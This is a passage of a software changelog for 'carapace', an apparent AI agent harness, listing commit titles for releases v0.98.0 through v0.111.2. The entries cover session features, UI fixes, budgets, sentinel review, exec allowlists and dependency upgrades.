- ♻️ refactor: remove dead budget alias remap
  ([`4c03e88`](https://github.com/thiesgerken/carapace/commit/4c03e889f7a44c6f062933f347e2dda2694936fc))

- ♻️ refactor: collapse sessions page endpoint
  ([`f2b368c`](https://github.com/thiesgerken/carapace/commit/f2b368c1347dd62b19ddcb38422d09500209c8e2))

### ⚡ Performance


- ⚡ perf: paginate session list loading
  ([`b5f9043`](https://github.com/thiesgerken/carapace/commit/b5f9043b66ba455c599e5f10df3ac60e74e65a6b))

## v0.111.2 (2026-05-03)


### 🐛 Bug Fixes


- 🐛 fix: sidebar session switching area
  ([`68c40d7`](https://github.com/thiesgerken/carapace/commit/68c40d73c470acd7129e50337c7731f667592717))

### Other


- add screenshot
  ([`845dd58`](https://github.com/thiesgerken/carapace/commit/845dd58a4b4ad3dee647b63bf6b4d63c035a2375))

- docs: enhance highlights section with icons for better readability
  ([`c8cacfa`](https://github.com/thiesgerken/carapace/commit/c8cacfad701d490e7ec59e5dd7d1106708bafefb))

  Co-authored-by: Copilot <copilot@github.com>

- clean roadmap
  ([`5bab579`](https://github.com/thiesgerken/carapace/commit/5bab5796e29c0b297fb7e2e816d81bd2a0f6ee79))

- docs: update project notes with AI usage disclaimer and personal motivations
  ([`4d00038`](https://github.com/thiesgerken/carapace/commit/4d000386435eae32fa80bb984a9b585ae3d749d6))

- docs: update project notes with AI usage disclaimer and personal project motivations
  ([`d6fedb3`](https://github.com/thiesgerken/carapace/commit/d6fedb3587d113589ccd2bac0b41baf6947a6971))

- Merge pull request #121 from thiesgerken/docs/branding
  ([`9aed92f`](https://github.com/thiesgerken/carapace/commit/9aed92f7459ed414e041d789e7b30fc27e08ae8e))

  📋 docs: enhance README with Bitwarden and Vaultwarden support for context-scoped credentials

- 📋 docs: enhance README with Bitwarden and Vaultwarden support for context-scoped credentials
  ([`510547c`](https://github.com/thiesgerken/carapace/commit/510547c69fc56047f2579031bf5b939776fd9706))

  Co-authored-by: Copilot <copilot@github.com>

- Merge pull request #120 from thiesgerken/docs/branding
  ([`00efe09`](https://github.com/thiesgerken/carapace/commit/00efe09ca0e373cb81df5c2975bfb59c8ca31ea6))

  📋 docs: nicer readme, add AI-generated logo

- fix: correct casing of _COMMIT_TRAILER_KEY to "carapace-session"
  ([`c862c52`](https://github.com/thiesgerken/carapace/commit/c862c52dba453d857637c29de78ce83f5fac43b5))

- refactor: standardize casing of "Carapace" to "carapace" across documentation and codebase
  ([`42631e4`](https://github.com/thiesgerken/carapace/commit/42631e438315afa8c1c27ad31b03b7d2002eb3a6))

- use banner
  ([`779c7e1`](https://github.com/thiesgerken/carapace/commit/779c7e1b525639e1d8e84f6471244120b1d38fb4))

- 📋 docs: update README formatting and remove unnecessary horizontal rule
  ([`453a721`](https://github.com/thiesgerken/carapace/commit/453a721f9c79322bac34c8d0c574d984198a9be7))

  Co-authored-by: Copilot <copilot@github.com>

- 📋 docs: nicer readme, add AI-generated logo
  ([`aea2f8b`](https://github.com/thiesgerken/carapace/commit/aea2f8bdafaf75f07c3dafa8267ead202e7bd74a))

  Co-authored-by: Copilot <copilot@github.com>

- 📋 docs: clarify roles of events.yaml and history.yaml better
  ([`314f2fb`](https://github.com/thiesgerken/carapace/commit/314f2fb8e53dc163ad1d29c644afe5f13ccddd1d))

## v0.111.1 (2026-05-02)


### ♻️ Refactoring


- ♻️Merge pull request #119 from thiesgerken/refactor/session_tests
  ([`594ff06`](https://github.com/thiesgerken/carapace/commit/594ff068dc5eac477b66383d05b8cc651ae7d0c4))

- ♻️ refactor: split session tests into multiple files
  ([`594ff06`](https://github.com/thiesgerken/carapace/commit/594ff068dc5eac477b66383d05b8cc651ae7d0c4))

- ♻️ refactor: remove redundant import of carapace.usage in test_session_engine_lifecycle.py
  ([`eb4e7bb`](https://github.com/thiesgerken/carapace/commit/eb4e7bb9b0d0f17d0bd0cb375f7b8ee69e8329a3))

  Co-authored-by: Copilot <copilot@github.com>

- ♻️ refactor: split session tests into multiple files
  ([`a3221e5`](https://github.com/thiesgerken/carapace/commit/a3221e52bb6e9caa6f95afb1cbd06bfd13eb17d6))

  Co-authored-by: Copilot <copilot@github.com>

## v0.111.0 (2026-05-02)


### ✨ Features


- ✨Merge pull request #118 from thiesgerken/feature/tool-budget
  ([`daec073`](https://github.com/thiesgerken/carapace/commit/daec0739177305476b692d470cfb0ab2527b4a1b))

- ✨ feat: make tool calls budgetable
  ([`daec073`](https://github.com/thiesgerken/carapace/commit/daec0739177305476b692d470cfb0ab2527b4a1b))

- ✨ feat: make tool calls budgetable
  ([`13364ef`](https://github.com/thiesgerken/carapace/commit/13364efb6a464596b31f034f43c8172ebc77292e))

  Co-authored-by: Copilot <copilot@github.com>

### 🐛 Bug Fixes


- 🐛 fix: correct tool call budget error messages and enforce budget regardless of verbose mode
  ([`aa0a031`](https://github.com/thiesgerken/carapace/commit/aa0a0313cb642c30bea1dd0fdd8c821cf5985d9a))

  Applied via @cursor push command

## v0.110.0 (2026-05-02)


### ✨ Features


- ✨Merge pull request #117 from thiesgerken/feature/sentinel-timeout
  ([`f2e4ede`](https://github.com/thiesgerken/carapace/commit/f2e4ede82a8017c6b582edf3f09bffcfef6eb75c))

- ✨ feat: add a timeout for the sentinel
  ([`f2e4ede`](https://github.com/thiesgerken/carapace/commit/f2e4ede82a8017c6b582edf3f09bffcfef6eb75c))

- ✨ feat: add a timeout for the sentinel
  ([`98dd3cc`](https://github.com/thiesgerken/carapace/commit/98dd3ccc182ca9ebca0cc75bdffde6bdd46e27d6))

## v0.109.0 (2026-05-02)


### ✨ Features


- ✨Merge pull request #116 from thiesgerken/feat/session-attributes-sidebar-controls
  ([`953481c`](https://github.com/thiesgerken/carapace/commit/953481cac0824bdf47df57dac0a895fb931351ac))

- ✨ feat: Add session attributes and sidebar controls
  ([`953481c`](https://github.com/thiesgerken/carapace/commit/953481cac0824bdf47df57dac0a895fb931351ac))

- ✨ feat: add session attributes and sidebar controls
  ([`8e83ed3`](https://github.com/thiesgerken/carapace/commit/8e83ed3032594ea384468cbada5cc7f50014783a))

### 🐛 Bug Fixes


- 🐛 fix: harden sidebar session updates
  ([`b68d744`](https://github.com/thiesgerken/carapace/commit/b68d7446dfc34660656d6f1e547b9b1fca832093))

- 🐛 fix: keep sessions active when unarchiving
  ([`a081be6`](https://github.com/thiesgerken/carapace/commit/a081be6fe08728160b7607b72d33c5ed9136bef7))

- 🐛 fix: reset forked session attributes
  ([`cf6a53c`](https://github.com/thiesgerken/carapace/commit/cf6a53cb530dbb9c878e0d6f7039968a9655f995))

- 🐛 fix: confirm sidebar destructive actions
  ([`11c06dc`](https://github.com/thiesgerken/carapace/commit/11c06dcd497253959fba720fb3ffd7504f45f10f))

## v0.108.1 (2026-05-02)


### 💄 UI/UX


- 💄 ui: update ApprovalBadge styles and icon sizes for improved UI consistency
  ([`058111d`](https://github.com/thiesgerken/carapace/commit/058111dc9913988e4539b4451ccd8837954a2e2d))

## v0.108.0 (2026-05-02)


### ✨ Features


- ✨ feat: implement auto-allow for exact domain in exec command and add corresponding tests
  ([`0c047e5`](https://github.com/thiesgerken/carapace/commit/0c047e5327faf8351639e46b70bbac3c3a854280))

  Co-authored-by: Copilot <copilot@github.com>

### Other


- ideas
  ([`642a9e4`](https://github.com/thiesgerken/carapace/commit/642a9e4ca19e324b65f822e3755177f3d3296549))

## v0.107.0 (2026-05-02)


### ✨ Features


- ✨Merge pull request #114 from thiesgerken/feat/persist-interrupted-llm-requests
  ([`648c6fa`](https://github.com/thiesgerken/carapace/commit/648c6faff42bae21fbf1a09285965f62146fbded))

- ✨ feat: Persist interrupted LLM requests on cancel
  ([`648c6fa`](https://github.com/thiesgerken/carapace/commit/648c6faff42bae21fbf1a09285965f62146fbded))

- ✨ feat: persist interrupted llm requests on cancel
  ([`91ac779`](https://github.com/thiesgerken/carapace/commit/91ac7796362687848fcd890d413142a65d5a99ec))

## v0.106.0 (2026-05-02)


### ✨ Features


- ✨Merge pull request #113 from thiesgerken/feature/auto-allow-read-execs
  ([`41199dc`](https://github.com/thiesgerken/carapace/commit/41199dc1b1406ab59c29c5e47cdbb645745e7cfb))

- ✨ feat: auto-allow some read-only exec ops
  ([`41199dc`](https://github.com/thiesgerken/carapace/commit/41199dc1b1406ab59c29c5e47cdbb645745e7cfb))

- ✨ feat: auto-allow some read-only exec ops
  ([`fb010c1`](https://github.com/thiesgerken/carapace/commit/fb010c1395e742e7b333789a5cd8c5c9c6e9a2ce))

- ✨ Merge pull request #111 from thiesgerken/fix/proxy-sentinel-domain-gating
  ([`f67a529`](https://github.com/thiesgerken/carapace/commit/f67a529e79c91fb7125982e9d41d4d1a497dd6a8))

- ✨ feat: Batch proxy sentinel domain reviews
  ([`f67a529`](https://github.com/thiesgerken/carapace/commit/f67a529e79c91fb7125982e9d41d4d1a497dd6a8))

### Other


- Merge branch 'fix/proxy-sentinel-domain-gating' into feature/auto-allow-read-execs
  ([`a2eaa4b`](https://github.com/thiesgerken/carapace/commit/a2eaa4bdd321c13cf22bc116e5b4bfde7bc34be8))

- Merge pull request #110 from thiesgerken/renovate/pnpm-action-setup-digest
  ([`875bea6`](https://github.com/thiesgerken/carapace/commit/875bea6c2ea9524cce1e3c9eb55f61447d181920))

- Fix proxy gating race and budget refund
  ([`7437bfe`](https://github.com/thiesgerken/carapace/commit/7437bfe73e0bfd823b28e5a3aa16e0fd6ea4778c))

- Show auto badge for reused domains
  ([`d87d5e9`](https://github.com/thiesgerken/carapace/commit/d87d5e9981008ea437a00b9716f9a3005f62394f))

- Deduplicate proxy domain UI rows
  ([`447d85d`](https://github.com/thiesgerken/carapace/commit/447d85dd4949a8be8a30ad6905c92fe47b6ab896))

- Merge remote-tracking branch 'origin/main' into fix/proxy-sentinel-domain-gating
  ([`3d5542b`](https://github.com/thiesgerken/carapace/commit/3d5542bc32719d3bc2852500603cc83d2c99a789))

### 🐛 Bug Fixes


- 🐛 fix: reject shell comments in exec allowlist
  ([`c7f5772`](https://github.com/thiesgerken/carapace/commit/c7f577241f882f8ae4dcfdb30558d96ea41a9747))

- 🐛 fix: tighten read-only exec allowlist matching
  ([`585f664`](https://github.com/thiesgerken/carapace/commit/585f664beaf9e0a958d12f60b7a77de25bf9f1ea))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm/action-setup digest to 26f6d4f
  ([`875bea6`](https://github.com/thiesgerken/carapace/commit/875bea6c2ea9524cce1e3c9eb55f61447d181920))

- ⬆️ chore: upgrade pnpm/action-setup digest to 26f6d4f
  ([`165779d`](https://github.com/thiesgerken/carapace/commit/165779d3936ce664a2c106bb0da61b467a5eab5c))

## v0.105.6 (2026-05-01)


### ✨ Features


- ✨Merge pull request #112 from thiesgerken/fix/model-override-persistence
  ([`1b37eae`](https://github.com/thiesgerken/carapace/commit/1b37eaebc3f4ec291ddacb6428888f198fe5e24f))

- ✨ feat: Persist model overrides across backend restarts
  ([`1b37eae`](https://github.com/thiesgerken/carapace/commit/1b37eaebc3f4ec291ddacb6428888f198fe5e24f))

### 🐛 Bug Fixes


- 🐛 fix: fall back from stale model overrides
  ([`90c3482`](https://github.com/thiesgerken/carapace/commit/90c34821732ae2b6d59846130d1cd5302907415e))

- 🐛 fix: persist model overrides across restarts
  ([`f2d4f8f`](https://github.com/thiesgerken/carapace/commit/f2d4f8fc5bf2858ba51a4becf4754b7bb04b9f8e))

### Other


- Fix proxy gating review follow-ups
  ([`33250be`](https://github.com/thiesgerken/carapace/commit/33250be2684af111df11a2d1e69da44918490c10))

- Simplify batched sentinel verdicts
  ([`1a6c75d`](https://github.com/thiesgerken/carapace/commit/1a6c75dd547993a2a37c7204bc01f596465a41ed))

- Fix proxy gating review feedback
  ([`6fa49e4`](https://github.com/thiesgerken/carapace/commit/6fa49e48a1182b801553573d408e910a9b8c3bc7))

- Batch proxy sentinel domain reviews
  ([`efc6ada`](https://github.com/thiesgerken/carapace/commit/efc6ada98d552df878d5ac947f9d72ae69d893c5))

- Fix proxy sentinel domain approval reuse and limits
  ([`72b3bf2`](https://github.com/thiesgerken/carapace/commit/72b3bf292302f1d29340809a15e2cf20cfca98bd))

## v0.105.5 (2026-05-01)


### 🐛 Bug Fixes


- 🐛 fix: add poppler-utils to Dockerfile dependencies
  ([`5992801`](https://github.com/thiesgerken/carapace/commit/5992801dd1d3851db1dbf6e05a583f05425ac2a1))

## v0.105.4 (2026-05-01)


### 🐛 Bug Fixes


- 🐛 fix: increase default timeout for SkillActivationProvider to 600 seconds
  ([`d5a4b8d`](https://github.com/thiesgerken/carapace/commit/d5a4b8d4a4588f3f8d647a188a68345f1f84a983))

## v0.105.3 (2026-05-01)


### 🐛 Bug Fixes


- 🐛 fix: set git config globally
  ([`eea4732`](https://github.com/thiesgerken/carapace/commit/eea47320d79c5a2d5808f53a7e83d2cb7d945ecc))

  Co-authored-by: Copilot <copilot@github.com>

## v0.105.2 (2026-05-01)


### 🐛 Bug Fixes


- 🐛 fix: improve formatting of sentinel review messages in ToolCallBadge
  ([`4c11dc5`](https://github.com/thiesgerken/carapace/commit/4c11dc595207e12d7061618de4b395e723e7727b))

  Co-authored-by: Copilot <copilot@github.com>

## v0.105.1 (2026-04-30)


### 🐛 Bug Fixes


- 🐛 fix: add tree to sandbox dockerfile
  ([`c6dedc3`](https://github.com/thiesgerken/carapace/commit/c6dedc356796387403e1858b88e42e46d83a8fa3))

## v0.105.0 (2026-04-30)


### ✨ Features


- ✨Merge pull request #109 from thiesgerken/feature/fork
  ([`420d6b5`](https://github.com/thiesgerken/carapace/commit/420d6b595e5afefa18dd1fe1514f1c7209600aed))

- ✨ feat: Add session fork action
  ([`420d6b5`](https://github.com/thiesgerken/carapace/commit/420d6b595e5afefa18dd1fe1514f1c7209600aed))

- ✨ feat: add session fork action
  ([`cb9ad37`](https://github.com/thiesgerken/carapace/commit/cb9ad37911659fa46c7673bec3cf793dc0304933))

### Other


- wording
  ([`71c632b`](https://github.com/thiesgerken/carapace/commit/71c632b1bc2c7c2f53da5d0120bc7fdfd6dc81c4))

## v0.104.1 (2026-04-29)


### ♻️ Refactoring


- ♻️Merge pull request #107 from thiesgerken/refactor/280426
  ([`97d82f8`](https://github.com/thiesgerken/carapace/commit/97d82f869365c7fc163600bb9bb383d9e006ac50))

- ♻️ refactor: frontend typing & engine.py split
  ([`97d82f8`](https://github.com/thiesgerken/carapace/commit/97d82f869365c7fc163600bb9bb383d9e006ac50))

### 🐛 Bug Fixes


- 🐛 fix: normalize replay contexts consistently
  ([`26ad78b`](https://github.com/thiesgerken/carapace/commit/26ad78bf4b257f48ac18ccac7e96e2fc2419b76a))

- 🐛 fix: mark unexpected output as terminal
  ([`a11fe36`](https://github.com/thiesgerken/carapace/commit/a11fe360977ddbd5eaf86de98c25ea246318a17a))

### Other


- Merge remote-tracking branch 'origin/main' into refactor/280426
  ([`66e8726`](https://github.com/thiesgerken/carapace/commit/66e8726cc9349449545bf4508107690242e9903b))

  # Conflicts: #	frontend/src/components/chat-view.tsx #	src/carapace/session/engine.py

## v0.104.0 (2026-04-29)


### Other


- Merge pull request #108 from thiesgerken/renovate/j178-prek-action-digest
  ([`aa2e915`](https://github.com/thiesgerken/carapace/commit/aa2e91588f53e1607182a2fe4a47fd3fc0049b57))

- fix: store current messages before resetting rollback reference in handleRetry
  ([`496524a`](https://github.com/thiesgerken/carapace/commit/496524afc13a04d2529aa73054a7e1aa19d5bfa6))

- implement reset rollback mechanism for error handling and message management
  ([`fa85753`](https://github.com/thiesgerken/carapace/commit/fa85753a1e03d45e76b10c2c230152d6a76b689a))

- update latest turn message index logic to handle completed turns
  ([`9490fc0`](https://github.com/thiesgerken/carapace/commit/9490fc0ce26f31db402d4925008e4f0b21ad6870))

- add history check for completed turn count excluding trailing requests
  ([`93b0da9`](https://github.com/thiesgerken/carapace/commit/93b0da976a8e4463fcfb3d9377e111bfd74dab0d))

  Co-authored-by: Copilot <copilot@github.com>

- polishing
  ([`6de70af`](https://github.com/thiesgerken/carapace/commit/6de70af221bb1592f0709d0d679cf27aefd3984f))

- refactor engine.py
  ([`b01626e`](https://github.com/thiesgerken/carapace/commit/b01626ef546b9dd25527afd69183c74e61d22d32))

  Co-authored-by: Copilot <copilot@github.com>

### ⬆️ Dependencies


- ⬆️ chore: upgrade j178/prek-action digest to 6ad8027
  ([`aa2e915`](https://github.com/thiesgerken/carapace/commit/aa2e91588f53e1607182a2fe4a47fd3fc0049b57))

- ⬆️ chore: upgrade j178/prek-action digest to 6ad8027
  ([`77a6384`](https://github.com/thiesgerken/carapace/commit/77a63843e9db8d8871b9be1adc7fd1e89711fad8))

### ✨ Features


- ✨Merge pull request #106 from thiesgerken/feature/retry_reset
  ([`5af2e0d`](https://github.com/thiesgerken/carapace/commit/5af2e0d06223b96184ac079355f7f119e341b6ba))

- ✨ feat: retry+reset for chat history
  ([`5af2e0d`](https://github.com/thiesgerken/carapace/commit/5af2e0d06223b96184ac079355f7f119e341b6ba))

- ✨ feat: retry+reset for chat history
  ([`93ddaa9`](https://github.com/thiesgerken/carapace/commit/93ddaa9b62389e371e77273f510aba5b91d47ec8))

  Co-authored-by: Copilot <copilot@github.com>

### 🐛 Bug Fixes


- 🐛 fix: clear rollback on disconnect
  ([`4187859`](https://github.com/thiesgerken/carapace/commit/418785916e18daf08550a0cbd18d17e55c957c39))

- 🐛 fix: gate reset ack on success
  ([`471d173`](https://github.com/thiesgerken/carapace/commit/471d173245a87f32de4b4023b1cceac05523a6ec))

- 🐛 fix: acknowledge reset rewind success
  ([`4dfea52`](https://github.com/thiesgerken/carapace/commit/4dfea52df99fb69ce2bf44a31be4f3dad264d440))

- 🐛 fix: distinguish terminal chat errors
  ([`d5c13f8`](https://github.com/thiesgerken/carapace/commit/d5c13f8ca78ddf9aa1a9110c8a526af0fdc4a74c))

- 🐛 fix: preserve empty model selection values
  ([`e973b37`](https://github.com/thiesgerken/carapace/commit/e973b3794a9e9604a2c0d4b5a3ca09164c11527a))

- 🐛 fix: address frontend decoding review comments
  ([`7199814`](https://github.com/thiesgerken/carapace/commit/71998147244524e27dbb14df9e218bc4093dab0b))

### ♻️ Refactoring


- ♻️ refactor: share command decoding helpers
  ([`448a8c7`](https://github.com/thiesgerken/carapace/commit/448a8c7dde601aa813de0d53586fc81d9360bcb5))

- ♻️ refactor: frontend typing
  ([`cbc6913`](https://github.com/thiesgerken/carapace/commit/cbc691324ff456e913196603417dc7946a5d7771))

## v0.103.1 (2026-04-28)


### ♻️ Refactoring


- ♻️ refactor: small linter changes
  ([`fe52812`](https://github.com/thiesgerken/carapace/commit/fe528128a0aa157783a40223f84673f6d05f5f9b))

## v0.103.0 (2026-04-28)


### ✨ Features


- ✨Merge pull request #105 from thiesgerken/feature/yaml_frontmatter
  ([`322e3a4`](https://github.com/thiesgerken/carapace/commit/322e3a43786204305d0a7d4443b06fa1b7464a10))

- ✨ feat: support putting carapace.yaml contents into SKILL.md frontmatter
  ([`322e3a4`](https://github.com/thiesgerken/carapace/commit/322e3a43786204305d0a7d4443b06fa1b7464a10))

- ✨ feat: support putting carapace.yaml contents into SKILL.md frontmatter
  ([`92d7115`](https://github.com/thiesgerken/carapace/commit/92d71159c7eaafd6c924b6f6d147c6ff6bd800f8))

  Co-authored-by: Copilot <copilot@github.com>

### Other


- fix tests
  ([`d01a8c1`](https://github.com/thiesgerken/carapace/commit/d01a8c156223262237a04bddb0c8e705b2a07650))

## v0.102.2 (2026-04-28)


### 💄 UI/UX


- 💄 ui: enhance message count display in sidebar with icon and accessibility improvements
  ([`bfb4225`](https://github.com/thiesgerken/carapace/commit/bfb422501e720b125034ba7f0408732852d6e7b7))

  Co-authored-by: Copilot <copilot@github.com>

### 🐛 Bug Fixes


- 🐛 fix: add validation for skill path length in access denial check
  ([`815c39f`](https://github.com/thiesgerken/carapace/commit/815c39f50f6bc32dee4566dd49c5917feb13ba12))

## v0.102.1 (2026-04-27)


### Other


- Merge pull request #101 from thiesgerken/renovate/lock-file-maintenance
  ([`ce0a0d9`](https://github.com/thiesgerken/carapace/commit/ce0a0d956c0a67437ccdd23575fae321a48dec0d))

### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`ce0a0d9`](https://github.com/thiesgerken/carapace/commit/ce0a0d956c0a67437ccdd23575fae321a48dec0d))

- ⬆️ chore: Lock file maintenance
  ([`2966b75`](https://github.com/thiesgerken/carapace/commit/2966b75fa7ace866b85c5e87fff19112a5cb7c40))

## v0.102.0 (2026-04-27)


### ✨ Features


- ✨Merge pull request #104 from thiesgerken/feature/thinkingbudget
  ([`ca347b6`](https://github.com/thiesgerken/carapace/commit/ca347b62c427b5abdb9d58fb46e8f11101544b16))

- ✨ feat: thinking budget tokens + enforce usage limits better + limit sentinel turns to 5
  ([`ca347b6`](https://github.com/thiesgerken/carapace/commit/ca347b62c427b5abdb9d58fb46e8f11101544b16))

- ✨ feat: thinking budget tokens + enforce usage limits better + limit sentinel turns to 5
  ([`52db42f`](https://github.com/thiesgerken/carapace/commit/52db42f7e9ae634684222960e48763d1f0345361))

### Other


- 5->10
  ([`be7a2dd`](https://github.com/thiesgerken/carapace/commit/be7a2dd2102ca9756108cc3b35a7ca52759287a8))

- add test for preserving explicit thinking false in model settings
  ([`8fd76e1`](https://github.com/thiesgerken/carapace/commit/8fd76e10f751e7befcad49edb6548a4a65a829ed))

- review comment
  ([`a1bc133`](https://github.com/thiesgerken/carapace/commit/a1bc133c9689a2a164468a5c6f48457e2eb32e84))

- add LLM request logging to title generation
  ([`e5be41a`](https://github.com/thiesgerken/carapace/commit/e5be41a8842bf3f571db305cb7cd1880df691b2e))

- Merge branch 'main' into feature/thinkingbudget
  ([`7d1e069`](https://github.com/thiesgerken/carapace/commit/7d1e069df775beab408db421b61dc938278cbe93))

## v0.101.1 (2026-04-27)


### 💄 UI/UX


- 💄 ui: hide "sentinel" label
  ([`0defda5`](https://github.com/thiesgerken/carapace/commit/0defda5d4297d8977aca3c5473d905b8f6322334))

### 🐛 Bug Fixes


- 🐛 fix: avoid calling npm at container startup
  ([`75e075b`](https://github.com/thiesgerken/carapace/commit/75e075b26b8c62c45dac929403b158fd14a8471d))

## v0.101.0 (2026-04-27)


### ✨ Features


- ✨ feat: add context count display to exec row
  ([`bd6e375`](https://github.com/thiesgerken/carapace/commit/bd6e375659226bee7be62b50fd7158a60151aece))

## v0.100.1 (2026-04-27)


### Other


- Merge pull request #103 from thiesgerken/renovate/ghcr.io-astral-sh-uv-python3.14-trixie-slim
  ([`7e1d9df`](https://github.com/thiesgerken/carapace/commit/7e1d9df332786cab76e2eb680faa0cb62ae44c74))

- Merge pull request #102 from thiesgerken/renovate/ghcr.io-astral-sh-uv
  ([`ae555ac`](https://github.com/thiesgerken/carapace/commit/ae555ac40dfa170c5ac13149b57e1365334f1386))

### ⬆️ Dependencies


- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to b3b7ad9
  ([`7e1d9df`](https://github.com/thiesgerken/carapace/commit/7e1d9df332786cab76e2eb680faa0cb62ae44c74))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to b3b7ad9
  ([`e977ba1`](https://github.com/thiesgerken/carapace/commit/e977ba174488974b731c585e803c90b18fc604d5))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 3b7b60a
  ([`ae555ac`](https://github.com/thiesgerken/carapace/commit/ae555ac40dfa170c5ac13149b57e1365334f1386))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 3b7b60a
  ([`834f36c`](https://github.com/thiesgerken/carapace/commit/834f36c0e55fa40ccc7311ebbe849a3befaedb3e))

## v0.100.0 (2026-04-27)


### ✨ Features


- ✨Merge pull request #100 from thiesgerken/feat/skill-command-aliases
  ([`6e52a95`](https://github.com/thiesgerken/carapace/commit/6e52a9516d5018a186383ffdfcd10ff8539d3359))

- ✨ feat: Add skill command aliases for activated skills
  ([`6e52a95`](https://github.com/thiesgerken/carapace/commit/6e52a9516d5018a186383ffdfcd10ff8539d3359))

- ✨ feat: enhance documentation for skill command aliases and update example skill
  ([`30200aa`](https://github.com/thiesgerken/carapace/commit/30200aa5a2acfdb0b576604379abdd0c8697f26b))

- ✨ feat: add skill command aliases
  ([`5ac05cf`](https://github.com/thiesgerken/carapace/commit/5ac05cfbb2eaf358e3e8165a5d3a47d726b99a4f))

### 🐛 Bug Fixes


- 🐛 fix: remove unnecessary check for skill command shim directory in command alias resolution
  ([`69b2d8b`](https://github.com/thiesgerken/carapace/commit/69b2d8bfd19382a30011ae70818aa22ce0f1ebee))

  Co-authored-by: Copilot <copilot@github.com>

- 🐛 fix: address command alias review feedback
  ([`2e8c49a`](https://github.com/thiesgerken/carapace/commit/2e8c49a2b3a67973cca8fc093c07d6e889cf1564))

- 🐛 fix: update warning message for automatic skill context addition
  ([`0eea34d`](https://github.com/thiesgerken/carapace/commit/0eea34d75e13acbba32c603ebc6f332b4d121414))

- 🐛 fix: remove obsolete skill command registration note from roadmap
  ([`82c6a8d`](https://github.com/thiesgerken/carapace/commit/82c6a8de8b7036ac4e441d36da36319ebc348297))

### Other


- update command alias handling to expose wrapper directory on PATH and simplify command resolution
  ([`a4d322b`](https://github.com/thiesgerken/carapace/commit/a4d322ba2625a57fbccd0796cd7861266fd1e990))

  Co-authored-by: Copilot <copilot@github.com>

## v0.99.0 (2026-04-26)


### Other


- Merge pull request #99 from thiesgerken/renovate/pnpm-10.x
  ([`02e0419`](https://github.com/thiesgerken/carapace/commit/02e041964b95c35ebe0cff2d061a0dfa63e6c3b1))

- Merge branch 'main' into feat/twemoji
  ([`496f317`](https://github.com/thiesgerken/carapace/commit/496f31772a1b127f1ce2647f77078b2d51666d9d))

- Merge branch 'feat/session-knowledge-archive' into feat/twemoji
  ([`3c02a60`](https://github.com/thiesgerken/carapace/commit/3c02a604e93763cf5d87b846c7c6a160732cddf1))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 10.33.2
  ([`02e0419`](https://github.com/thiesgerken/carapace/commit/02e041964b95c35ebe0cff2d061a0dfa63e6c3b1))

- ⬆️ chore: upgrade pnpm to 10.33.2
  ([`b2f1de0`](https://github.com/thiesgerken/carapace/commit/b2f1de089d2f2e2c03406945171356fcce97497a))

### ✨ Features


- ✨Merge pull request #98 from thiesgerken/feat/twemoji
  ([`5494a5e`](https://github.com/thiesgerken/carapace/commit/5494a5ed6ecde7fc860447c3b577e5a70fc3c6b7))

- ✨ feat: use twemoji emojis and bundle them
  ([`5494a5e`](https://github.com/thiesgerken/carapace/commit/5494a5ed6ecde7fc860447c3b577e5a70fc3c6b7))

- ✨ feat: use twemoji emojis and bundle them
  ([`3652988`](https://github.com/thiesgerken/carapace/commit/365298847ea6de542ca15733fafd8fe8e276513f))

  Co-authored-by: Copilot <copilot@github.com>

### 🐛 Bug Fixes


- 🐛 fix: harden twemoji rendering flow
  ([`0980377`](https://github.com/thiesgerken/carapace/commit/09803777d18f28beeaadc2b1123f99ed7e8b4d4e))

## v0.98.0 (2026-04-26)


### ✨ Features


- ✨Merge pull request #97 from thiesgerken/feat/session-knowledge-archive
  ([`37d7d61`](https://github.com/thiesgerken/carapace/commit/37d7d61e79f11cebb7138fb9d9a8db0a3e109098))

- ✨ Add session knowledge saving as json
  ([`37d7d61`](https://github.com/thiesgerken/carapace/commit/37d7d61e79f11cebb7138fb9d9a8db0a3e109098))

- ✨ feat: add ripgrep to Dockerfile dependencies
  ([`749dd68`](https://github.com/thiesgerken/carapace/commit/749dd68da6b161e946cc819d08cbbc344298965c))

  Co-authored-by: Copilot <copilot@github.com>

- ✨ feat: update session archive commit message format to reflect add/update actions
  ([`8689e3c`](https://github.com/thiesgerken/carapace/commit/8689e3ce471b6c76a7c87cc367c996ce284a3471))

- ✨ feat: push knowledge commits to remote
  ([`aaec5ec`](https://github.com/thiesgerken/carapace/commit/aaec5ec6e7a8793fc1e8b2610e55c07229ac1114))

- ✨ feat: archive sessions to knowledge repo
  ([`86e49cb`](https://github.com/thiesgerken/carapace/commit/86e49cb0303ac5b13ef0085133296a019114c393))

### 🐛 Bug Fixes


- 🐛 fix: preserve active session state during privacy updates
  ([`fad5762`](https://github.com/thiesgerken/carapace/commit/fad5762462efb8190b565cb2e6e2547ec8bece4e))

- 🐛 fix: harden session state updates
  ([`a1e6284`](https://github.com/thiesgerken/carapace/commit/a1e6284e7560e3c4a6ca11be8b640ad637545ddc))

- 🐛 fix: address session archive review comments
  ([`558158b`](https://github.com/thiesgerken/carapace/commit/558158b1710b84d0c6398e39c635c51ec1e408a5))

- 🐛 fix: address archive review feedback
  ([`46910a6`](https://github.com/thiesgerken/carapace/commit/46910a692944ddd4083f59f6cfa71567cf21ae52))

- 🐛 fix: avoid firefox layout break on history load
  ([`67c437d`](https://github.com/thiesgerken/carapace/commit/67c437d431c534b66b6c0fce975a3fb2e766344a))

- 🐛 fix: address PR review comments
  ([`23006e6`](https://github.com/thiesgerken/carapace/commit/23006e6c7950c03774be048d4cb12b7fa79f2b2e))

- 🐛 fix: dedupe unchanged session autosaves
  ([`87bafe4`](https://github.com/thiesgerken/carapace/commit/87bafe4baaa97b3e78e1e8b93969061a04a4afad))

### ♻️ Refactoring


- ♻️ refactor: hide active session internals
  ([`5be55f6`](https://github.com/thiesgerken/carapace/commit/5be55f697d0207405ff4831b40f23518f1b48d5e))

- ♻️ refactor: fix chat view indentation
  ([`842efb5`](https://github.com/thiesgerken/carapace/commit/842efb54b3bfa915b6e08a5b2e4d286d7a24a012))

- ♻️ refactor: rename session archive settings to commit
  ([`94dde65`](https://github.com/thiesgerken/carapace/commit/94dde650f2fb199dfb6ce002eb53b017d034ae92))

### 💄 UI/UX


